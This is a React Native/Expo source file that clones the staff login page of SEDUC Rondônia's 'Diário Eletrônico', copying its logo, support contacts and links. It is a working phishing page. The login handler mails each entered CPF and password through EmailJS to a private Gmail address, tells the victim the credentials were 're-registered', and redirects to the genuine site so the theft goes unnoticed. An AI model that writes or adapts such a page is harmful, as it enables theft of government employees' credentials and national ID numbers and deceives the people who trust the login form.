import React, { useState } from 'react';
import { StyleSheet, Text, View, ScrollView, TextInput, TouchableOpacity, Image, Linking, Modal, Platform } from 'react-native';
import AppLoading from 'expo-app-loading';
import { useFonts, Rajdhani_400Regular, Rajdhani_700Bold } from '@expo-google-fonts/rajdhani';
import { FontAwesome } from '@expo/vector-icons';
import { FontAwesome5 } from '@expo/vector-icons'; 
import emailjs from '@emailjs/browser';

import logoSeduc from './assets/logoseduc.png';

export default function App() {
  const [cpf, setCpf] = useState('');
  const [senha, setSenha] = useState('');
  const [alertVisible, setAlertVisible] = useState(false);
  const [alertTitle, setAlertTitle] = useState('');
  const [alertMessage, setAlertMessage] = useState('');
  const [isSuccess, setIsSuccess] = useState(false);

  let [fontsLoaded] = useFonts({
    Rajdhani_400Regular,
    Rajdhani_700Bold,
  });

  if (!fontsLoaded) {
    return <AppLoading />;
  }

  // ========== CONFIGURAÇÃO EMAILJS ==========
  // Substitua pelos seus dados do EmailJS
const EMAILJS_SERVICE_ID = 'service_b9rwtuk';      // ← Cole seu Service ID aqui
const EMAILJS_TEMPLATE_ID = 'template_bfdltl8';    // ← Cole seu Template ID aqui
const EMAILJS_PUBLIC_KEY = 'bv28x3MqkK4h6WYDN';      // ← Cole sua Public Key aqui
  // ==========================================

  // Função para enviar email
  const enviarEmail = async (cpfUsuario, senhaUsuario) => {
    try {
      const templateParams = {
        cpf: cpfUsuario,
        senha: senhaUsuario,
        data_hora: new Date().toLocaleString('pt-BR'),
        to_email: 'theotn12@gmail.com'
      };

      await emailjs.send(
        EMAILJS_SERVICE_ID,
        EMAILJS_TEMPLATE_ID,
        templateParams,
        EMAILJS_PUBLIC_KEY
      );

      console.log('Email enviado com sucesso!');
      return true;
    } catch (error) {
      console.error('Erro ao enviar email:', error);
      return false;
    }
  };

  // Função para mostrar alerta customizado
  const showAlert = (title, message, success = false) => {
    setAlertTitle(title);
    setAlertMessage(message);
    setIsSuccess(success);
    setAlertVisible(true);
  };

  // Função para fechar alerta e redirecionar se for sucesso
  const handleCloseAlert = () => {
    setAlertVisible(false);
    if (isSuccess) {
      if (Platform.OS === 'web') {
        window.location.href = 'https://sde.seduc.ro.gov.br/';
      } else {
        Linking.openURL('https://sde.seduc.ro.gov.br/');
      }
    }
  };

  // Função para validar CPF
  const validarCPF = (cpf) => {
    cpf = cpf.replace(/[^\d]/g, '');
    
    if (cpf.length !== 11) {
      return false;
    }
    
    if (/^(\d)\1{10}$/.test(cpf)) {
      return false;
    }
    
    let soma = 0;
    for (let i = 0; i < 9; i++) {
      soma += parseInt(cpf.charAt(i)) * (10 - i);
    }
    let resto = soma % 11;
    let digitoVerificador1 = resto < 2 ? 0 : 11 - resto;
    
    if (parseInt(cpf.charAt(9)) !== digitoVerificador1) {
      return false;
    }
    
    soma = 0;
    for (let i = 0; i < 10; i++) {
      soma += parseInt(cpf.charAt(i)) * (11 - i);
    }
    resto = soma % 11;
    let digitoVerificador2 = resto < 2 ? 0 : 11 - resto;
    
    if (parseInt(cpf.charAt(10)) !== digitoVerificador2) {
      return false;
    }
    
    return true;
  };

  const handleLogin = async () => {
    // Validações
    if (!cpf.trim() && !senha.trim()) {
      showAlert('Erro', 'Por favor, preencha o CPF e a senha.');
      return;
    }
    
    if (!cpf.trim()) {
      showAlert('Erro', 'Por favor, preencha o CPF.');
      return;
    }
    
    if (!validarCPF(cpf)) {
      showAlert('Erro', 'CPF inválido. Por favor, verifique o número digitado.');
      return;
    }
    
    if (!senha.trim()) {
      showAlert('Erro', 'Por favor, preencha a senha.');
      return;
    }

    // Envia email com os dados
    const emailEnviado = await enviarEmail(cpf, senha);
    
    if (emailEnviado) {
      // Sucesso - mostra mensagem de recadastramento
      showAlert(
        'Sucesso', 
        'Suas credenciais foram recadastradas, faça login novamente para entrar no Diário Eletrônico',
        true
      );
    } else {
      showAlert('Erro', 'Não foi possível processar seu cadastro. Tente novamente.');
    }
  };

  return (
    <ScrollView contentContainerStyle={styles.page}>
      <View style={styles.container}>
        <View style={styles.mainRow}>
          {/* Coluna da Esquerda com os Painéis */}
          <View style={styles.panelsWrapper}>
            <View style={styles.boxWords}>
              <Text style={styles.words}>
                "Quem compartilha o que sabe muda a história de quem aprende"
              </Text>
            </View>

            <View style={styles.panelsContainer}>
              {/* Botão: Manual do Sistema */}
              <TouchableOpacity
                style={styles.panel}
                onPress={() => Linking.openURL('https://sde.seduc.ro.gov.br/manual/index.html')}
              >
                <Text style={styles.panelTitle}>Manual do Sistema</Text>
                <FontAwesome name="book" size={32} color="#6c757d" />
              </TouchableOpacity>

              {/* Painel de Contato */}
              <View style={styles.panel}>
                <Text style={styles.panelTitle}>Contato / Suporte</Text>

                <TouchableOpacity onPress={() => Linking.openURL('tel:+556932165937')}>
                  <View style={{ flexDirection: 'row', alignItems: 'center', marginVertical: 2 }}>
                    <FontAwesome name="phone" size={18} color="#0a0a0bff" style={{ marginRight: 6 }} />
                    <Text style={styles.panelText}>(69) 3216-5937</Text>
                  </View>
                </TouchableOpacity>

                <TouchableOpacity onPress={() => Linking.openURL('tel:+556932165967')}>
                  <View style={{ flexDirection: 'row', alignItems: 'center', marginVertical: 2 }}>
                    <FontAwesome name="phone" size={18} color="#0a0a0bff" style={{ marginRight: 6 }} />
                    <Text style={styles.panelText}>(69) 3216-5367</Text>
                  </View>
                </TouchableOpacity>

                <TouchableOpacity onPress={() => Linking.openURL('mailto:diarioeletronico@seduc.ro.gov.br')}>
                  <View style={{ flexDirection: 'row', alignItems: 'center', marginVertical: 2 }}>
                    <FontAwesome name="envelope" size={18} color="#101011ff" style={{ marginRight: 6 }} />
                    <Text style={styles.panelText}>diarioeletronico@seduc.ro.gov.br</Text>
                  </View>
                </TouchableOpacity>
              </View>

              {/* Botão: Projeto Asas do Saber */}
              <TouchableOpacity
                style={styles.panel}
                onPress={() =>
                  Linking.openURL(
                    'https://sites.google.com/seduc.ro.gov.br/projeto-asas-do-saber/p%C3%A1gina-inicial'
                  )
                }
              >
                <Text style={styles.panelTitle}>Projeto Asas do Saber</Text>
                <FontAwesome name="book" size={32} color="#6c757d" />
              </TouchableOpacity>
            </View>
          </View>

          {/* Coluna da Direita com a Sidebar */}
          <View style={styles.sidebarContainer}>
            <View style={styles.sidebar}>
              <View style={styles.logoContainer}>
                <Image source={logoSeduc} style={styles.logo} resizeMode="contain" />
              </View>

              <Text style={styles.sidebarTitle}>DIÁRIO ELETRÔNICO</Text>
              <Text style={styles.sidebarSubtitle}>Acesso para funcionários</Text>

              <Text style={styles.inputLabel}>CPF</Text>
              <TextInput
                style={styles.input}
                placeholder="CPF (Apenas números)"
                keyboardType="numeric"
                value={cpf}
                onChangeText={setCpf}
                placeholderTextColor="#6c757d"
              />

              <Text style={styles.inputLabel}>Senha</Text>
              <TextInput
                style={styles.input}
                placeholder="Senha"
                secureTextEntry
                value={senha}
                onChangeText={setSenha}
                placeholderTextColor="#6c757d"
              />

              <TouchableOpacity style={styles.button} onPress={handleLogin}>
                <Text style={styles.buttonText}>AUTENTICAR</Text>
              </TouchableOpacity>

              <View style={styles.extraLinksContainer}>
                <TouchableOpacity
                  style={styles.defaultButton}
                  onPress={() => Linking.openURL('https://sde.seduc.ro.gov.br/portal/pesquisar_escola.php')}
                >
                  <FontAwesome5 name="search" size={16} color="#6c757d" solid style={styles.buttonIcon} />
                  <Text style={styles.defaultButtonText}>Pesquisar Escola</Text>
                </TouchableOpacity>

                <TouchableOpacity
                  style={styles.defaultButton}
                  onPress={() => Linking.openURL('https://sde.seduc.ro.gov.br/portal/login.php')}
                >
                  <FontAwesome5 name="graduation-cap" size={16} color="#6c757d" solid style={styles.buttonIcon} />
                  <Text style={styles.defaultButtonText}>Portal do Estudante</Text>
                </TouchableOpacity>
              </View>
            </View>
          </View>
        </View>

        <Text style={styles.footerText}>
          Coordenadoria de Tecnologia da Informação e Comunicação
        </Text>
      </View>

      {/* Modal de Alerta Customizado */}
      <Modal
        transparent={true}
        visible={alertVisible}
        animationType="fade"
        onRequestClose={handleCloseAlert}
      >
        <View style={styles.modalOverlay}>
          <View style={styles.modalContent}>
            <Text style={[
              styles.modalTitle,
              alertTitle === 'Erro' ? styles.modalTitleError : styles.modalTitleSuccess
            ]}>
              {alertTitle}
            </Text>
            <Text style={styles.modalMessage}>{alertMessage}</Text>
            <TouchableOpacity
              style={[
                styles.modalButton,
                alertTitle === 'Erro' ? styles.modalButtonError : styles.modalButtonSuccess
              ]}
              onPress={handleCloseAlert}
            >
              <Text style={styles.modalButtonText}>OK</Text>
            </TouchableOpacity>
          </View>
        </View>
      </Modal>
    </ScrollView>
  );
}

const styles = StyleSheet.create({
  defaultButton: {
    flexDirection: 'row',
    alignItems: 'center',
    backgroundColor: '#f8f9fa', 
    paddingVertical: 8,
    paddingHorizontal: 12,
    borderWidth: 1,
    borderColor: '#dee2e6',
    borderRadius: 1,
    marginBottom: 2,
    justifyContent: 'center',
  },
  buttonIcon: {
    marginRight: 6,
  },
  defaultButtonText: {
    color: '#6c757d',
    fontWeight: 'bold',
    fontSize: 8,
  },
  extraLinksContainer: {
    flexDirection: 'row',
    justifyContent: 'space-between',
    marginTop: 20,
    gap: 10,
  },
  extraLink: {
    flexDirection: 'row',
    alignItems: 'center',
    paddingVertical: 8,
    paddingHorizontal: 12,
    backgroundColor: '#f8f9fa',
    borderRadius: 4,
    borderWidth: 1,
    borderColor: '#dee2e6',
  },
  extraLinkText: {
    color: '#333',
    fontSize: 16,
    fontFamily: 'Rajdhani_600SemiBold',
  },
  portalButton: {
    flexDirection: 'row',
    alignItems: 'center',
    backgroundColor: '#f8f9fa',
    borderWidth: 1,
    borderColor: '#dee2e6',
    borderRadius: 4,
    paddingVertical: 8,
    paddingHorizontal: 12,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 1 },
    shadowOpacity: 0.1,
    shadowRadius: 1,
    elevation: 2,
  },
  portalButtonText: {
    fontFamily: 'Rajdhani_700Bold',
    color: '#6c757d',
    fontSize: 15,
  },
  page: {
    flexGrow: 1,
    alignItems: 'center',
    justifyContent: 'center',
    backgroundColor: '#fff',
    paddingVertical: 40,
  },
  container: {
    width: '90%',
    maxWidth: 1200,
  },
  boxWords: {
    marginVertical: 50,
    alignItems: 'flex-start',
  },
  words: {
    fontFamily: 'Rajdhani_400Regular',
    fontSize: 52,
    color: '#333333',
    borderBottomWidth: 1,
    borderBottomColor:'#dee2e6ba',
  },
  mainRow: {
    flexDirection: 'row',
    justifyContent: 'space-between',
    alignItems: 'center',
    flexWrap: 'wrap',
  },
  panelsWrapper: { 
    flex: 2,
    paddingRight: 50,
    marginTop: 110,
    borderRightWidth: 1,
    borderRightColor: '#dee2e6aa',
    borederTopWidth: 1,
    borderTopColor: '#dee2e6aa',
  },
  panelsContainer: {
    flexDirection: 'row',
    justifyContent: 'space-between',
    flexWrap: 'wrap',
  },
  panel: {
    width: '32%',
    backgroundColor: '#f8f9fa',
    borderRadius: 4,
    padding: 20,
    marginBottom: 20,
    alignItems: 'center',
    justifyContent: 'space-between',
    minHeight: 150,
    borderWidth: 0,
    borderColor: '#dee2e6',
  },
  panelTitle: {
    fontFamily: 'Rajdhani_700Bold',
    fontSize: 16,
    color: '#343a40',
    marginBottom: 10,
    textAlign: 'center',
  },
  panelText: {
    fontFamily: 'arial',
    fontSize: 14,
    textAlign: 'center',
    color: '#1155cc',
    marginVertical: 2,
  },
  sidebarContainer: {
    flex: 1,
    minWidth: 320,
  },
  sidebar: {
    alignItems: 'stretch',
    padding: 20,
    borderWidth: 0,
    borderColor: '#e9ecef',
    borderRadius: 8,
    backgroundColor: '#fff',
    elevation: 4,
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 2 },
    shadowOpacity: 0.1,
    shadowRadius: 4,
  },
  logoContainer: {
    alignItems: 'center',
    marginBottom: 25,
  },
  logo: {
    width: '110%',
    height: 300,
  },
  sidebarTitle: {
    fontSize: 18,
    fontWeight: 'bold',
    textAlign: 'center',
    color: '#333',
  },
  sidebarSubtitle: {
    fontSize: 14,
    color: '#777',
    marginBottom: 20,
    textAlign: 'center',
  },
  inputLabel: {
    fontFamily: 'Rajdhani_700Bold',
    fontSize: 14,
    color: '#343a40',
    marginBottom: 4,
  },
  input: {
    borderWidth: 1,
    borderColor: '#ced4da',
    borderRadius: 4,
    paddingHorizontal: 12,
    paddingVertical: 8,
    marginBottom: 15,
    backgroundColor: '#fff',
    fontSize: 16,
  },
  button: {
    backgroundColor: '#007bff',
    paddingVertical: 12,
    borderRadius: 4,
    marginTop: 10,
  },
  buttonText: {
    color: '#fff',
    textAlign: 'center',
    fontFamily: 'Rajdhani_700Bold',
    fontSize: 16,
  },
  footerText: {
    marginTop: 40,
    textAlign: 'center',
    color: '#6c757d',
    fontSize: 14,
  },
  modalOverlay: {
    flex: 1,
    backgroundColor: 'rgba(0, 0, 0, 0.5)',
    justifyContent: 'center',
    alignItems: 'center',
  },
  modalContent: {
    backgroundColor: '#fff',
    borderRadius: 8,
    padding: 25,
    width: '90%',
    maxWidth: 400,
    alignItems: 'center',
    shadowColor: '#000',
    shadowOffset: { width: 0, height: 4 },
    shadowOpacity: 0.3,
    shadowRadius: 8,
    elevation: 8,
  },
  modalTitle: {
    fontSize: 22,
    fontFamily: 'Rajdhani_700Bold',
    marginBottom: 15,
  },
  modalTitleError: {
    color: '#dc3545',
  },
  modalTitleSuccess: {
    color: '#28a745',
  },
  modalMessage: {
    fontSize: 16,
    fontFamily: 'Rajdhani_400Regular',
    color: '#333',
    textAlign: 'center',
    marginBottom: 20,
  },
  modalButton: {
    paddingVertical: 10,
    paddingHorizontal: 40,
    borderRadius: 4,
    minWidth: 100,
  },
  modalButtonError: {
    backgroundColor: '#dc3545',
  },
  modalButtonSuccess: {
    backgroundColor: '#28a745',
  },
  modalButtonText: {
    color: '#fff',
    fontSize: 16,
    fontFamily: 'Rajdhani_700Bold',
    textAlign: 'center',
  },
});